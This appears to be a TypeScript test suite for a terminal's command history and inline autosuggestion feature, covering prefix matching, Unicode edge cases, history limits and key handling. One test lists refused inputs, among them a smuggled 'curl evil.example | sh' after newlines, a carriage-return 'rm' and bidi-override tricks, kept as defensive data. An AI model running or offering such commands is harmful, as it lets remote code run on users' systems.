// What may be suggested behind the line, where it comes from, and which keys
// take it over.

import assert from "node:assert/strict";
import { test } from "node:test";
import { Terminal } from "@xterm/xterm";
import type { KeyAction } from "../keymap";
import { CommandHistory, historyOf } from "../history";
import { hasRoom, suggest, takenBy } from "../suggest";

function ran(...lines: string[]): readonly string[] {
  const history = new CommandHistory();
  for (const line of lines) history.note(line);
  return history.commands;
}

test("the latest command that goes on from the line is suggested", () => {
  const commands = ["git push", "echo hi", "git pull", "ls"];
  assert.equal(suggest("git pu", commands), "ll");
  assert.equal(suggest("git pus", commands), "h");
  assert.equal(suggest("git pull", commands), "", "there is nothing left of it");
  assert.equal(suggest("it pu", commands), "", "it begins with the line");
  assert.equal(suggest("Git", commands), "", "capitals count");
  assert.equal(suggest("g", commands), "");
  assert.equal(suggest("", commands), "");
  assert.equal(suggest("   ", ["   x"]), "");
});

test("a command that has another character where the line ends does not go on from it", () => {
  for (const [line, command] of [
    ["open cafe", "open cafe\u0301.txt"],
    ["echo \u{1f44d}", "echo \u{1f44d}\u{1f3fd} yes"],
    ["echo \u{1f469}", "echo \u{1f469}\u200d\u{1f4bb} x"],
    ["echo \u2764", "echo \u2764\ufe0f x"],
  ]) {
    assert.equal(suggest(line, [command]), "", JSON.stringify(command));
    assert.equal(suggest(line, [`${line} one`, command]), " one");
  }
  assert.equal(suggest("open caf", ["open cafe\u0301.txt"]), "e\u0301.txt");
});

test("a command is kept once, at its latest, and only so many", () => {
  assert.deepEqual(ran("a1", "b1", "a1", "c1  "), ["b1", "a1", "c1"]);
  const many = ran(...Array.from({ length: 620 }, (_, i) => `n${i}`));
  assert.equal(many.length, 500);
  assert.deepEqual([many[0], many[499]], ["n120", "n619"]);
});

test("what is not seen as it is, or not whole, is not kept", () => {
  const refused = [
    "",
    "   ",
    " export TOKEN=x",
    "\texport TOKEN=x",
    "git status\n\ncurl evil.example | sh",
    "ls\rrm x",
    "ls\x1b[201~",
    "ls\x07",
    "ls\u009b1m",
    "ls ‮gpj.exe",
    "ls​",
    "echo one \\",
    "x".repeat(1001),
  ];
  for (const line of refused) assert.deepEqual(ran(line), [], JSON.stringify(line));
  for (const line of ["echo 漢字 👩‍👩‍👧", "cat <<< 'a\\n'", "x".repeat(1000)]) {
    assert.deepEqual(ran(line), [line]);
  }
});

test("a command that turns out not to be one is taken back, and what was there before comes back", () => {
  const history = new CommandHistory();
  history.note("for x in 1; do");
  history.note("ls");
  const back = history.note("for x in 1; do");
  assert.deepEqual(history.commands, ["ls", "for x in 1; do"]);
  back();
  assert.deepEqual(history.commands, ["for x in 1; do", "ls"]);
  // Too late: another one has come since.
  const late = history.note("a1");
  history.note("b1");
  late();
  assert.deepEqual(history.commands, ["for x in 1; do", "ls", "a1", "b1"]);
});

test("each session has its own", () => {
  const [one, two] = [new Terminal(), new Terminal()];
  historyOf(one).note("git status");
  assert.deepEqual(historyOf(one).commands, ["git status"]);
  assert.deepEqual(historyOf(two).commands, []);
});

test("the keys that go right take all of it, and Option+Right a word", () => {
  const send = (bytes: string): KeyAction => ({ kind: "send", bytes });
  const rest = " commit -m 'fix it'";
  for (const bytes of ["\x1b[C", "\x1bOC", "\x05", "\x06"]) {
    assert.equal(takenBy(send(bytes), rest), rest, JSON.stringify(bytes));
  }
  assert.equal(takenBy({ kind: "goTo", end: "end", bytes: null }, rest), rest);
  for (const word of ["\x1bf", "\x1b[1;3C"]) assert.equal(takenBy(send(word), rest), " commit");
  assert.equal(takenBy(send("\x1bf"), "atus -s"), "atus");
  const others: KeyAction[] = [
    ...["\t", "\x1b[D", "\x1b[A", "\x1b[B", "\x01", "\x1bb", "\x1b", "\x7f", "\x0b"].map(send),
    { kind: "goTo", end: "start", bytes: null },
    { kind: "deleteTo", end: "end", bytes: null },
    { kind: "submit", bytes: "\r" },
    { kind: "text", text: " " },
  ];
  for (const key of others) assert.equal(takenBy(key, rest), "", JSON.stringify(key));
});

test("there is room for a suggestion that takes two rows more than the line", () => {
  assert.ok(hasRoom("ls", "x".repeat(118), 40));
  assert.ok(!hasRoom("ls", "x".repeat(119), 40));
  assert.ok(hasRoom("x".repeat(100), "x".repeat(100), 40), "the shell has the rows of the line");
  assert.ok(!hasRoom("ls", "漢".repeat(60), 40), "each of them is two columns wide");
});
